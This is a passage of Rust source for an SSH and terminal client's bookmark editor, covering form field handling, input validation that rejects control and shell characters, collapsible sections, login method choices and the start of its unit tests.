            "agent_path" => self.agent_path = v,
            "proxy_host" => self.proxy_host = v,
            "proxy_port" => self.proxy_port = v,
            "proxy_user" => self.proxy_user = v,
            "proxy_command" => self.proxy_command = v,
            "keepalive_interval" => self.keepalive_interval = v,
            "keepalive_max" => self.keepalive_max = v,
            "mosh_ports" => self.mosh_ports = v,
            "et_port" => self.et_port = v,
            "server_path" => self.server_path = v,
            "session_address" => self.session_address = v,
            "start_dir" => self.start_dir = v,
            "startup_input" => self.startup_input = v,
            "term" => self.term = v,
            "shell" => self.shell = v,
            "font_family" => self.font_family = v,
            "font_size" => self.font_size = v,
            "rdp_domain" => self.rdp_domain = v,
            "rdp_width" => self.rdp_width = v,
            "rdp_height" => self.rdp_height = v,
            _ => {
                if !self.st.set_text(id, &v) {
                    self.set_list_text(id, v)
                }
            }
        }
    }

    /// Every text field id the current rows need, in display order.
    pub fn text_ids(&self) -> Vec<String> {
        let mut v: Vec<String> = [
            "title",
            "color",
            "description",
            "tags",
            "host",
            "port",
            "user",
            "key_path",
            "cert_path",
            "agent_path",
            "proxy_host",
            "proxy_port",
            "proxy_user",
            "proxy_command",
            "keepalive_interval",
            "keepalive_max",
            "mosh_ports",
            "et_port",
            "server_path",
            "session_address",
            "start_dir",
            "startup_input",
            "term",
            "shell",
            "font_family",
            "font_size",
            "rdp_domain",
            "rdp_width",
            "rdp_height",
        ]
        .iter()
        .map(|s| s.to_string())
        .collect();
        v.extend(
            crate::streams::form::StreamForm::TEXT_IDS
                .iter()
                .map(|s| s.to_string()),
        );
        for (i, h) in self.jumps.iter().enumerate() {
            if !h.is_ref {
                for f in ["host", "port", "user", "key"] {
                    v.push(format!("jump.{i}.{f}"));
                }
            }
        }
        for i in 0..self.forwards.len() {
            for f in ["name", "bind_host", "bind_port", "dest_host", "dest_port"] {
                v.push(format!("fwd.{i}.{f}"));
            }
        }
        for i in 0..self.env.len() {
            v.push(format!("env.{i}.k"));
            v.push(format!("env.{i}.v"));
        }
        for slot in self.ref_slots() {
            if let Some(r) = self.refs.get(&slot) {
                v.extend(r.fields().iter().map(|(i, ..)| field_id(&slot, *i)));
            }
        }
        v
    }

    fn list_text(&self, id: &str) -> Option<String> {
        let mut it = id.split('.');
        let (list, idx, field) = (it.next()?, it.next()?.parse::<usize>().ok()?, it.next()?);
        match list {
            "jump" => {
                let h = self.jumps.get(idx)?;
                Some(match field {
                    "host" => h.host.clone(),
                    "port" => h.port.clone(),
                    "user" => h.user.clone(),
                    "key" => h.key_path.clone(),
                    _ => return None,
                })
            }
            "fwd" => {
                let f = self.forwards.get(idx)?;
                Some(match field {
                    "name" => f.name.clone(),
                    "bind_host" => f.bind_host.clone(),
                    "bind_port" => f.bind_port.clone(),
                    "dest_host" => f.dest_host.clone(),
                    "dest_port" => f.dest_port.clone(),
                    _ => return None,
                })
            }
            "env" => {
                let (k, v) = self.env.get(idx)?;
                Some(if field == "k" { k.clone() } else { v.clone() })
            }
            _ => None,
        }
    }

    fn set_list_text(&mut self, id: &str, v: String) {
        let mut it = id.split('.');
        let (Some(list), Some(i), Some(field)) = (
            it.next(),
            it.next().and_then(|i| i.parse::<usize>().ok()),
            it.next(),
        ) else {
            return;
        };
        match list {
            "jump" => {
                if let Some(h) = self.jumps.get_mut(i) {
                    match field {
                        "host" => h.host = v,
                        "port" => h.port = v,
                        "user" => h.user = v,
                        "key" => h.key_path = v,
                        _ => {}
                    }
                }
            }
            "fwd" => {
                if let Some(f) = self.forwards.get_mut(i) {
                    match field {
                        "name" => f.name = v,
                        "bind_host" => f.bind_host = v,
                        "bind_port" => f.bind_port = v,
                        "dest_host" => f.dest_host = v,
                        "dest_port" => f.dest_port = v,
                        _ => {}
                    }
                }
            }
            "env" => {
                if let Some(e) = self.env.get_mut(i) {
                    if field == "k" {
                        e.0 = v;
                    } else {
                        e.1 = v;
                    }
                }
            }
            _ => {}
        }
    }
}

// ----------------------------------------------------------------- helpers

/// `#abc`, `abc123` or `#AABBCC` to `#aabbcc`.
pub fn normalize_hex(s: &str) -> Option<String> {
    let t = s.trim().trim_start_matches('#');
    if t.len() == 6 && t.chars().all(|c| c.is_ascii_hexdigit()) {
        Some(format!("#{}", t.to_lowercase()))
    } else {
        None
    }
}

// -------------------------------------------------------------- validation

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Severity {
    Error,
    /// Shown, does not block saving.
    Warning,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct FieldError {
    pub id: String,
    pub message: String,
    pub severity: Severity,
}

fn err(id: impl Into<String>, m: impl Into<String>) -> FieldError {
    FieldError {
        id: id.into(),
        message: m.into(),
        severity: Severity::Error,
    }
}
fn warn(id: impl Into<String>, m: impl Into<String>) -> FieldError {
    FieldError {
        id: id.into(),
        message: m.into(),
        severity: Severity::Warning,
    }
}

fn port_check(id: &str, v: &str, allow_zero: bool, out: &mut Vec<FieldError>) {
    match v.trim().parse::<u32>() {
        Ok(p) if p <= 65535 && (allow_zero || p >= 1) => {}
        _ => out.push(err(
            id,
            if allow_zero {
                "Port must be 0 to 65535 (0 picks a free port)."
            } else {
                "Port must be 1 to 65535."
            },
        )),
    }
}

fn opt_uint(id: &str, v: &str, max: u32, what: &str, out: &mut Vec<FieldError>) {
    let t = v.trim();
    if t.is_empty() {
        return;
    }
    match t.parse::<u32>() {
        Ok(n) if n <= max => {}
        _ => out.push(err(
            id,
            format!("{what} must be a whole number up to {max}, or empty."),
        )),
    }
}

#[cfg(test)]
pub fn validate_form(m: &FormModel) -> Vec<FieldError> {
    validate_form_with(m, false)
}

/// The hint under an SSH bookmark's User name field. It must say what `validate_form_with`
/// does: the name is required unless ssh_config names a user for the host (`alias_known`).
pub fn user_hint(alias_known: bool) -> &'static str {
    if alias_known {
        "Optional: the user from your SSH config file is used."
    } else {
        "Required."
    }
}

/// `alias_known`: ssh_config has an entry for the host (so the user name may be left empty).
pub fn validate_form_with(m: &FormModel, alias_known: bool) -> Vec<FieldError> {
    let mut out = Vec::new();
    if matches!(m.kind, Kind::Other(_)) {
        return out;
    }
    if m.title.trim().is_empty() {
        out.push(err("title", "A title is required."));
    }
    let c = m.color.trim();
    if !c.is_empty() && normalize_hex(c).is_none() {
        out.push(err("color", "Use a colour like #3b82f6 (six hex digits)."));
    }
    let fs = m.font_size.trim();
    if !fs.is_empty() && !fs.parse::<f32>().is_ok_and(|f| (1.0..=200.0).contains(&f)) {
        out.push(err(
            "font_size",
            "Font size must be 1 to 200, or empty for the default.",
        ));
    }
    // What is typed into a shell or used as a directory is one line of plain text: a start
    // directory of Ctrl-U + a command + CR would otherwise run that command.
    for (id, v, what) in [
        ("start_dir", &m.start_dir, "The start directory"),
        ("startup_input", &m.startup_input, "The startup input"),
    ] {
        if has_control_chars(v) {
            out.push(err(
                id,
                format!("{what} must be one line of plain text (no control characters)."),
            ));
        }
    }
    // Environment names.
    let mut seen = std::collections::HashSet::new();
    for (i, (k, _)) in m.env.iter().enumerate() {
        let k = k.trim();
        let id = format!("env.{i}.k");
        if k.is_empty() {
            out.push(err(id, "Name the variable."));
        } else if m.kind != Kind::Telnet
            && (!k
                .chars()
                .next()
                .is_some_and(|c| c.is_ascii_alphabetic() || c == '_')
                || !k.chars().all(|c| c.is_ascii_alphanumeric() || c == '_'))
        {
            out.push(err(
                id,
                "Use letters, digits and underscores, not starting with a digit.",
            ));
        } else if !seen.insert(k.to_string()) {
            out.push(err(id, "This variable is set twice."));
        }
    }
    match m.kind {
        Kind::Local => {}
        Kind::Ssh => validate_ssh(m, alias_known, &mut out),
        Kind::Telnet => {
            for (id, msg) in crate::streams::form::telnet_problems(
                &m.host,
                &m.port,
                &m.term,
                &m.username,
                &m.env,
                &m.st,
            ) {
                out.push(err(id, msg));
            }
        }
        Kind::Serial => {
            for (id, msg) in crate::streams::form::serial_problems(&m.st) {
                out.push(err(id, msg));
            }
        }
        Kind::Rdp => validate_remote_desktop(m, true, &mut out),
        Kind::Vnc => validate_remote_desktop(m, false, &mut out),
        Kind::Other(_) => {}
    }
    for slot in m.ref_slots() {
        // An unchanged stored reference is the store's to judge, not the form's.
        if let Some(r) = m.refs.get(&slot)
            && let Err((i, why)) = r.reference()
        {
            out.push(err(field_id(&slot, i), why));
        }
    }
    out
}

fn validate_remote_desktop(m: &FormModel, is_rdp: bool, out: &mut Vec<FieldError>) {
    let host = m.host.trim();
    if host.is_empty() {
        out.push(err("host", "Enter a host name."));
    } else if !valid_host(host) {
        out.push(err(
            "host",
            "This is not a valid host name or address (no spaces or control characters).",
        ));
    }
    port_check("port", &m.port, false, out);
    let user = m.username.trim();
    if !user.is_empty() && !valid_user(user) {
        out.push(err(
            "user",
            "This is not a valid user name (no spaces or control characters).",
        ));
    }
    if is_rdp {
        if has_control_chars(&m.rdp_domain) {
            out.push(err(
                "rdp_domain",
                "The domain must be one line of plain text (no control characters).",
            ));
        }
        let w = m
            .rdp_width
            .trim()
            .parse::<u16>()
            .ok()
            .filter(|&n| (1..=4096).contains(&n));
        let h = m
            .rdp_height
            .trim()
            .parse::<u16>()
            .ok()
            .filter(|&n| (1..=4096).contains(&n));
        if w.is_none() {
            out.push(err("rdp_width", "Width must be 1 to 4096."));
        }
        if h.is_none() {
            out.push(err("rdp_height", "Height must be 1 to 4096."));
        }
        if let (Some(w), Some(h)) = (w, h)
            && usize::from(w) * usize::from(h) > 8_388_608
        {
            out.push(err(
                "rdp_height",
                "Resolution exceeds the 8.3 megapixel framebuffer limit (max 4096x2048).",
            ));
        }
    }
}

fn validate_ssh(m: &FormModel, alias_known: bool, out: &mut Vec<FieldError>) {
    let host = m.host.trim();
    if host.is_empty() {
        out.push(err("host", "Enter a host name."));
    } else if !valid_host(host) {
        out.push(err(
            "host",
            "This is not a valid host name or address (no spaces or shell characters).",
        ));
    }
    // An empty port is the usual one (22), shown as a placeholder in the field.
    if !m.port.trim().is_empty() {
        port_check("port", &m.port, false, out);
    }
    if auth_choice(m) == Some(AuthChoice::KeyFile) && m.key_path.trim().is_empty() {
        out.push(err("key_path", "Choose a key file."));
    }
    let user = m.username.trim();
    if user.is_empty() {
        // An ssh_config entry for this host can supply it (the bookmark's own value wins when set).
        if !alias_known {
            out.push(err("user", "Enter a user name."));
        }
    } else if !valid_user(user) {
        out.push(err(
            "user",
            "This is not a valid user name (no spaces, control or shell characters).",
        ));
    }
    if auth_order(&m.auth).is_empty() && !m.use_agent {
        out.push(err("auth", "Enable at least one way to log in."));
    }
    opt_uint(
        "keepalive_interval",
        &m.keepalive_interval,
        86_400,
        "Keepalive interval",
        out,
    );
    opt_uint(
        "keepalive_max",
        &m.keepalive_max,
        1000,
        "Keepalive count",
        out,
    );
    // Only the fields of the chosen session are on screen, so only they are judged.
    match m.transport {
        SshTransport::Mosh if port_range(&m.mosh_ports).is_err() => {
            out.push(err(
                "mosh_ports",
                "Enter a port, or a range such as 60000:61000.",
            ));
        }
        SshTransport::EternalTerminal if !m.et_port.trim().is_empty() => {
            port_check("et_port", &m.et_port, false, out);
        }
        _ => {}
    }
    let program = m.server_path.trim();
    if matches!(
        m.transport,
        SshTransport::Mosh | SshTransport::EternalTerminal
    ) && (program.starts_with('-') || program.contains('='))
    {
        out.push(err(
            "server_path",
            "This is not a program path: it may not start with - or hold =.",
        ));
    }
    match m.proxy {
        ProxyChoice::None => {}
        ProxyChoice::Command => {
            if m.proxy_command.trim().is_empty() {
                out.push(err(
                    "proxy_command",
                    "Enter the command that carries the connection, or choose another proxy.",
                ));
            }
        }
        _ => {
            let h = m.proxy_host.trim();
            if h.is_empty() {
                out.push(err("proxy_host", "A proxy host is required."));
            } else if !valid_host(h) {
                out.push(err("proxy_host", "This is not a valid proxy host."));
            }
            port_check("proxy_port", &m.proxy_port, false, out);
            if !m.proxy_user.trim().is_empty() && !valid_user(m.proxy_user.trim()) {
                out.push(err("proxy_user", "This is not a valid proxy user name."));
            }
        }
    }
    for (i, h) in m.jumps.iter().enumerate() {
        if h.is_ref {
            if h.bookmark_id.is_empty() {
                out.push(err(
                    format!("jump.{i}.ref"),
                    "Choose the saved bookmark to jump through.",
                ));
            }
        } else {
            if h.host.trim().is_empty() {
                out.push(err(format!("jump.{i}.host"), "A host is required."));
            } else if !valid_host(h.host.trim()) {
                out.push(err(
                    format!("jump.{i}.host"),
                    "Not a valid host name or address.",
                ));
            }
            if !h.port.trim().is_empty() {
                port_check(&format!("jump.{i}.port"), &h.port, false, out);
            }
            if h.user.trim().is_empty() || !valid_user(h.user.trim()) {
                out.push(err(
                    format!("jump.{i}.user"),
                    "A valid user name is required.",
                ));
            }
            if auth_order(&h.auth).is_empty() && !h.use_agent {
                out.push(err(
                    format!("jump.{i}.auth"),
                    "Enable at least one way to log in.",
                ));
            }
        }
    }
    for (i, f) in m.forwards.iter().enumerate() {
        let id = |n: &str| format!("fwd.{i}.{n}");
        port_check(&id("bind_port"), &f.bind_port, true, out);
        let b = f.bind_host.trim();
        if !b.is_empty() {
            if b != "*" && !valid_host(b) {
                out.push(err(id("bind_host"), "Not a valid bind address."));
            } else if !is_loopback_bind(b) {
                out.push(warn(
                    id("bind_host"),
                    format!(
                        "{b} is not loopback: other machines on the network can reach this forward."
                    ),
                ));
            }
        }
        match f.kind {
            FwdKind::Local | FwdKind::Remote => {
                if f.dest_host.trim().is_empty() {
                    out.push(err(id("dest_host"), "A destination host is required."));
                } else if !valid_host(f.dest_host.trim()) {
                    out.push(err(id("dest_host"), "Not a valid destination host."));
                }
                port_check(&id("dest_port"), &f.dest_port, false, out);
            }
            FwdKind::Dynamic => {}
        }
    }
}

/// The sections of the editor that fold away. All of them start closed; a closed header shows
/// one line of what is set in it ([`fold_summary`]).
#[derive(Clone, Copy, Debug, PartialEq, Eq, Hash)]
pub enum Fold {
    /// Group, profile, colour tag, environment label, description, tags.
    Details,
    /// Theme, font family and size for this bookmark.
    Appearance,
    /// The session log choice for this bookmark.
    Logging,
    /// Everything about the connection or shell that a first connection does not need
    /// (SSH, local shell).
    Advanced,
    /// Inside `Advanced`.
    Jumps,
    /// Inside `Advanced`.
    Forwards,
}

impl Fold {
    pub fn title(self) -> &'static str {
        match self {
            Fold::Details => "Details",
            Fold::Appearance => "Appearance",
            Fold::Logging => "Session log",
            Fold::Advanced => "Advanced",
            Fold::Jumps => "Jump hosts",
            Fold::Forwards => "Port forwarding",
        }
    }

    /// The fold this one sits in.
    pub fn parent(self) -> Option<Fold> {
        match self {
            Fold::Jumps | Fold::Forwards => Some(Fold::Advanced),
            _ => None,
        }
    }
}

/// The top-level folds a bookmark type shows, in order. Telnet, serial, RDP and VNC keep their
/// own connection section (not folded) and fold only what is shared.
pub fn folds_of(kind: &Kind) -> Vec<Fold> {
    match kind {
        Kind::Ssh | Kind::Local => vec![
            Fold::Details,
            Fold::Appearance,
            Fold::Logging,
            Fold::Advanced,
        ],
        Kind::Telnet | Kind::Serial => vec![Fold::Details, Fold::Appearance, Fold::Logging],
        Kind::Rdp | Kind::Vnc => vec![Fold::Details],
        Kind::Other(_) => Vec::new(),
    }
}

/// `""` is the usual range; `P` one port; `LOW:HIGH` a range.
fn port_range(v: &str) -> Result<Option<(u16, u16)>, ()> {
    let v = v.trim();
    if v.is_empty() {
        return Ok(None);
    }
    let (low, high) = v.split_once(':').unwrap_or((v, v));
    match (low.trim().parse::<u16>(), high.trim().parse::<u16>()) {
        (Ok(l), Ok(h)) if l > 0 && l <= h => Ok(Some((l, h))),
        _ => Err(()),
    }
}

/// The section a field lives in (`None`: always visible, or not in a folding section).
pub fn fold_of_field(kind: &Kind, id: &str) -> Option<Fold> {
    let advanced = matches!(kind, Kind::Ssh | Kind::Local);
    match id {
        _ if advanced && id.starts_with("ref:hop.") => Some(Fold::Jumps),
        _ if advanced && id.starts_with("ref:proxy.") => Some(Fold::Advanced),
        "color" | "description" | "tags" => Some(Fold::Details),
        "font_size" | "font_family" => Some(Fold::Appearance),
        _ if advanced && id.starts_with("jump.") => Some(Fold::Jumps),
        _ if advanced && id.starts_with("fwd.") => Some(Fold::Forwards),
        "auth" | "cert_path" | "agent_path" | "keepalive_interval" | "keepalive_max" | "term"
        | "proxy_host" | "proxy_port" | "proxy_user" | "proxy_command" | "mosh_ports"
        | "et_port" | "server_path" | "session_address"
            if *kind == Kind::Ssh =>
        {
            Some(Fold::Advanced)
        }
        "start_dir" | "startup_input" if advanced => Some(Fold::Advanced),
        _ if advanced && id.starts_with("env.") => Some(Fold::Advanced),
        _ => None,
    }
}

/// Sections that hold a blocking error, with the sections they sit in: opened when Save or Test
/// is pressed, so the field that stops the save is on screen.
pub fn folds_with_errors(kind: &Kind, errs: &[FieldError]) -> Vec<Fold> {
    let mut v: Vec<Fold> = Vec::new();
    for e in errs.iter().filter(|e| e.severity == Severity::Error) {
        let mut f = fold_of_field(kind, &e.id);
        while let Some(x) = f {
            if !v.contains(&x) {
                v.push(x);
            }
            f = x.parent();
        }
    }
    v
}

/// Which sections start open: none. A closed header says what is set inside it, for a saved
/// bookmark too, and a blocking error opens its section when Save is pressed.
pub fn initial_folds(_m: &FormModel, _new: bool) -> std::collections::HashSet<Fold> {
    std::collections::HashSet::new()
}

/// The common way to log in, as one choice. `Automatic` is the stored default (keys and the
/// agent, then the password, then keyboard-interactive); the others narrow it to one way.
/// A bookmark whose methods match none of them (a custom order) has no choice selected
/// ([`auth_choice`] is `None`) and its order is edited under Advanced.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum AuthChoice {
    Automatic,
    Password,
    KeyFile,
    Agent,
}

pub const AUTH_CHOICES: [AuthChoice; 4] = [
    AuthChoice::Automatic,
    AuthChoice::Password,
    AuthChoice::KeyFile,
    AuthChoice::Agent,
];

impl AuthChoice {
    pub fn label(self) -> &'static str {
        match self {
            AuthChoice::Automatic => "Automatic",
            AuthChoice::Password => "Password",
            AuthChoice::KeyFile => "Key file",
            AuthChoice::Agent => "SSH agent",
        }
    }
}

/// Only a method order that is neither the default nor one of the single choices is "custom".
pub fn auth_is_custom(m: &FormModel) -> bool {
    auth_choice(m).is_none() && auth_order(&m.auth) != default_auth_order()
}

/// Which choice the stored methods amount to.
pub fn auth_choice(m: &FormModel) -> Option<AuthChoice> {
    let order = auth_order(&m.auth);
    if order == default_auth_order() && m.use_agent {
        Some(AuthChoice::Automatic)
    } else if order == [AuthMethod::Password] && !m.use_agent {
        Some(AuthChoice::Password)
    } else if order == [AuthMethod::PublicKey] && !m.use_agent {
        Some(AuthChoice::KeyFile)
    } else if order == [AuthMethod::PublicKey] && m.use_agent {
        Some(AuthChoice::Agent)
    } else {
        None
    }
}

/// Make the stored methods say `c`. Key file, certificate, agent socket and every saved secret
/// are left alone; methods that are switched off keep their place in the list.
pub fn set_auth_choice(m: &mut FormModel, c: AuthChoice) {
    // Already the choice: the stored order stays as it is (it may differ in what is switched off).
    if auth_choice(m) == Some(c) {
        return;
    }
    let (order, agent) = match c {
        AuthChoice::Automatic => (default_auth_order(), true),
        AuthChoice::Password => (vec![AuthMethod::Password], false),
        AuthChoice::KeyFile => (vec![AuthMethod::PublicKey], false),
        AuthChoice::Agent => (vec![AuthMethod::PublicKey], true),
    };
    m.auth = auth_entries(&order);
    m.use_agent = agent;
}

/// The rows under the login choice in Basics, by their field id (`password`, `key_path`,
/// `passphrase`), when nothing is saved. The key passphrase only appears with a key file in
/// play. "SSH agent" shows the key file too: the agent is tried first, then the key file
/// (`connect::mapping::map_auth` gives `[Agent, PublicKey]` for it).
#[cfg(test)]
pub fn auth_rows(m: &FormModel) -> Vec<&'static str> {
    auth_rows_for(m, false, false)
}

/// [`auth_rows`], plus the password and passphrase rows when one is saved, whatever the choice:
/// they hold the way to remove it, and what is typed into a row that is not shown is never saved
/// ([`secrets_hidden_by`]).
pub fn auth_rows_for(
    m: &FormModel,
    password_saved: bool,
    passphrase_saved: bool,
) -> Vec<&'static str> {
    let mut v = match auth_choice(m) {
        Some(AuthChoice::Password) => vec!["password"],
        Some(AuthChoice::KeyFile | AuthChoice::Agent) => vec!["key_path", "passphrase"],
        Some(AuthChoice::Automatic) | None => {
            let mut v = vec!["password", "key_path"];
            if !m.key_path.trim().is_empty() {
                v.push("passphrase");
            }
            v
        }
    };
    if password_saved && !v.contains(&"password") {
        v.insert(0, "password");
    }
    if passphrase_saved && !v.contains(&"passphrase") {
        v.push("passphrase");
    }
    v
}

/// The one-line toast for typed text cleared because its row is no longer shown.
pub fn hidden_secrets_toast(password: bool, passphrase: bool) -> Option<&'static str> {
    match (password, passphrase) {
        (false, false) => None,
        (true, false) => {
            Some("The typed password was cleared: this way of logging in does not use it.")
        }
        (false, true) => {
            Some("The typed passphrase was cleared: this way of logging in does not use it.")
        }
        (true, true) => Some(
            "The typed password and passphrase were cleared: this way of logging in does not use them.",
        ),
    }
}

/// Which typed secrets a set of shown rows no longer holds: `(password, passphrase)`, true when
/// something was typed into a row that is not shown (it would be saved without being seen).
pub fn secrets_hidden_by(
    rows: &[&str],
    password_typed: bool,
    passphrase_typed: bool,
) -> (bool, bool) {
    (
        password_typed && !rows.contains(&"password"),
        passphrase_typed && !rows.contains(&"passphrase"),
    )
}

/// How Basics shows the jump hosts of an SSH bookmark.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum ViaRow {
    /// No jump host: a picker of saved bookmarks.
    None,
    /// One saved bookmark: its picker, with Remove.
    One,
    /// A host typed in, or more than one hop: edited under Advanced, Jump hosts.
    Many,
}

pub fn via_row(jumps: &[HopForm]) -> ViaRow {
    match jumps {
        [] => ViaRow::None,
        [h] if h.is_ref => ViaRow::One,
        _ => ViaRow::Many,
    }
}

/// What the editor opens on, by field id, in order. SSH: title, type, host, port, user name and
/// the login choice with its rows. Local shell: title, type, shell. The other types show their
/// whole connection section (not split yet), so this is empty for them.
#[cfg(test)]
pub fn basics_fields(m: &FormModel) -> Vec<&'static str> {
    match m.kind {
        Kind::Ssh => {
            let mut v = vec!["title", "kind", "host", "port", "user", "auth"];
            v.extend(auth_rows(m));
            v
        }
        Kind::Local => vec!["title", "kind", "shell"],
        _ => Vec::new(),
    }
}

/// `a · b · c`, or `defaults` when nothing is set.
fn join_parts(parts: Vec<String>) -> String {
    if parts.is_empty() {
        "defaults".to_string()
    } else {
        parts.join(" \u{b7} ")
    }
}

fn count_label(n: usize, one: &str, many: &str) -> String {
    if n == 1 {
        format!("1 {one}")
    } else {
        format!("{n} {many}")
    }
}

fn details_summary(m: &FormModel) -> String {
    let mut p = Vec::new();
    if m.group_id.is_some() {
        p.push("group".to_string());
    }
    if m.profile_id.is_some() {
        p.push("profile".to_string());
    }
    if !m.color.trim().is_empty() {
        p.push("colour tag".to_string());
    }
    if m.env_label.is_some() {
        p.push("environment label".to_string());
    }
    if !m.description.trim().is_empty() {
        p.push("description".to_string());
    }
    let tags = m.tags.split(',').filter(|t| !t.trim().is_empty()).count();
    if tags > 0 {
        p.push(count_label(tags, "tag", "tags"));
    }
    join_parts(p)
}

fn appearance_summary(m: &FormModel) -> String {
    let mut p = Vec::new();
    if m.theme_id.is_some() {
        p.push("theme".to_string());
    }
    let fam = m.font_family.trim();
    if !fam.is_empty() {
        let short: String = fam.chars().take(24).collect();
        p.push(short);
    }
    let size = m.font_size.trim();
    if !size.is_empty() {
        p.push(format!("size {size}"));
    }
    join_parts(p)
}

fn logging_summary(m: &FormModel) -> String {
    use nekoterm_store::model::LogKind;
    match m.st.log_mode {
        None => "uses the Settings choice".to_string(),
        Some(LogKind::Off) => "off".to_string(),
        Some(LogKind::Raw) => "raw".to_string(),
        Some(LogKind::Text) => "text".to_string(),
    }
}

fn jump_summary(m: &FormModel) -> Option<String> {
    match m.jumps.as_slice() {
        [] => None,
        [h] if !h.is_ref && !h.host.trim().is_empty() => {
            Some(format!("Jump host: {}", h.host.trim()))
        }
        [_] => Some("Jump host".to_string()),
        h => Some(format!("{} jump hosts", h.len())),
    }
}

/// What is set under Advanced, one short line: `Jump host: bastion · 2 forwards`.
fn advanced_summary(m: &FormModel) -> String {
    let mut p = Vec::new();
    let named_env = m.env.iter().filter(|(k, _)| !k.trim().is_empty()).count();
    if m.kind == Kind::Ssh {
        if auth_choice(m).is_none() {
            p.push("custom login order".to_string());
        }
        if !m.cert_path.trim().is_empty() {
            p.push("certificate".to_string());
        }
        if !m.agent_path.trim().is_empty() {
            p.push("agent socket".to_string());
        }
        p.extend(jump_summary(m));
        match m.proxy {
            ProxyChoice::None => {}
            ProxyChoice::Socks5 => p.push("SOCKS5 proxy".to_string()),
            ProxyChoice::Http => p.push("HTTP proxy".to_string()),
            ProxyChoice::Command => p.push("proxy command".to_string()),
        }
        if !m.forwards.is_empty() {
            p.push(count_label(m.forwards.len(), "forward", "forwards"));
        }
        let ka = m.keepalive_interval.trim();
        if !ka.is_empty() {
            p.push(format!("keepalive {ka}s"));
        } else if !m.keepalive_max.trim().is_empty() {
            p.push("keepalive count".to_string());
        }
        if m.legacy {
            p.push("legacy algorithms".to_string());
        }
        match m.x11 {
            nekoterm_store::model::X11Mode::Off => {}
            nekoterm_store::model::X11Mode::Restricted => p.push("X11".to_string()),
            nekoterm_store::model::X11Mode::Trusted => p.push("X11 (trusted)".to_string()),
        }
        if m.agent_forwarding {
            p.push("agent forwarding".to_string());
        }
        match m.transport {
            SshTransport::Mosh => p.push("Mosh".to_string()),
            SshTransport::EternalTerminal => p.push("Eternal Terminal".to_string()),
            _ => {}
        }
        let term = m.term.trim();
        if !term.is_empty() && term != DEFAULT_TERM {
            p.push(format!("terminal {term}"));
        }
    } else if !m.args.is_empty() {
        p.push("arguments".to_string());
    }
    if !m.start_dir.trim().is_empty() {
        p.push("start directory".to_string());
    }
    if !m.startup_input.trim().is_empty() {
        p.push("startup input".to_string());
    }
    if named_env > 0 {
        p.push(count_label(named_env, "variable", "variables"));
    }
    join_parts(p)
}

/// A short line for a closed section's header.
pub fn fold_summary(f: Fold, m: &FormModel) -> Option<String> {
    Some(match f {
        Fold::Details => details_summary(m),
        Fold::Appearance => appearance_summary(m),
        Fold::Logging => logging_summary(m),
        Fold::Advanced => advanced_summary(m),
        Fold::Jumps => match m.jumps.len() {
            0 => "none".to_string(),
            1 => "1 host".to_string(),
            n => format!("{n} hosts"),
        },
        Fold::Forwards => match m.forwards.len() {
            0 => "none".to_string(),
            1 => "1 forward".to_string(),
            n => format!("{n} forwards"),
        },
    })
}

/// What a new SSH bookmark sends as its terminal type; not worth a mention in a summary.
pub const DEFAULT_TERM: &str = "xterm-256color";

/// The terminal types offered next to the Terminal type field (the field still takes any name).
pub const TERM_CHOICES: [&str; 5] = [
    "xterm-256color",
    "xterm",
    "screen-256color",
    "vt100",
    "linux",
];

pub fn has_blocking(errs: &[FieldError]) -> bool {
    errs.iter().any(|e| e.severity == Severity::Error)
}

pub fn first_blocking(errs: &[FieldError]) -> Option<&FieldError> {
    errs.iter().find(|e| e.severity == Severity::Error)
}

/// The errors worth showing now: a field is judged only after the user has edited it, and every
/// field is judged once Save or Test was pressed. (Blocking decisions use the full list.)
pub fn visible_errors<'a>(
    errs: &'a [FieldError],
    touched: &std::collections::HashSet<String>,
    attempted: bool,
) -> Vec<&'a FieldError> {
    errs.iter()
        .filter(|e| attempted || touched.contains(&e.id))
        .collect()
}

/// Is `slot` one this build knows a reference can be in (of some type of bookmark)?
fn is_ref_slot(slot: &str) -> bool {
    slot == slots::PASSWORD
        || slot == slots::PASSPHRASE
        || slot == slots::PROXY_PASSWORD
        || slot
            .strip_prefix("hop.")
            .is_some_and(|r| r.ends_with(".password") || r.ends_with(".passphrase"))
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    #[test]
    fn every_section_starts_closed_for_a_new_and_a_saved_bookmark() {
        let mut m = FormModel::new_ssh(None);
        assert!(initial_folds(&m, true).is_empty());
        m.jumps.push(HopForm::new_inline());
        m.forwards.push(FwdForm::new());
        assert!(initial_folds(&m, false).is_empty());
    }

    #[test]
    fn each_type_shows_its_own_folds() {
        assert_eq!(
            folds_of(&Kind::Ssh),
            vec![
                Fold::Details,
                Fold::Appearance,
                Fold::Logging,
                Fold::Advanced
            ]
        );
        assert_eq!(folds_of(&Kind::Local), folds_of(&Kind::Ssh));
        assert_eq!(
            folds_of(&Kind::Telnet),
            vec![Fold::Details, Fold::Appearance, Fold::Logging]
        );
        assert_eq!(folds_of(&Kind::Rdp), vec![Fold::Details]);
        assert!(folds_of(&Kind::Other("x".into())).is_empty());
    }

    #[test]
    fn an_error_inside_a_closed_section_names_the_sections_to_open() {
        let errs = vec![
            err("host", "x"),
            err("jump.0.host", "x"),
            err("fwd.1.bind_port", "x"),
            warn("fwd.1.bind_host", "w"),
            err("auth", "x"),
            err("color", "x"),
        ];
        assert_eq!(
            folds_with_errors(&Kind::Ssh, &errs),
            vec![Fold::Jumps, Fold::Advanced, Fold::Forwards, Fold::Details]
        );
        assert_eq!(fold_of_field(&Kind::Ssh, "host"), None);
        assert_eq!(fold_of_field(&Kind::Ssh, "key_path"), None);
        assert_eq!(
            fold_of_field(&Kind::Ssh, "keepalive_max"),
            Some(Fold::Advanced)
        );
        assert_eq!(
            fold_of_field(&Kind::Local, "start_dir"),
            Some(Fold::Advanced)
        );
        // Telnet's terminal type and environment sit in its own (unfolded) section.
        assert_eq!(fold_of_field(&Kind::Telnet, "term"), None);
        assert_eq!(
            fold_of_field(&Kind::Telnet, "font_size"),
            Some(Fold::Appearance)
        );
    }

    #[test]
    fn a_new_ssh_bookmark_opens_on_the_basics_only() {
        let m = FormModel::new_ssh(None);
        assert_eq!(
            basics_fields(&m),
            vec![
                "title", "kind", "host", "port", "user", "auth", "password", "key_path"
            ]
        );
        // Nothing of the folded groups is a basic.
        for id in [
            "color",
            "description",
            "tags",
            "font_family",
            "font_size",
            "term",
            "start_dir",
            "startup_input",
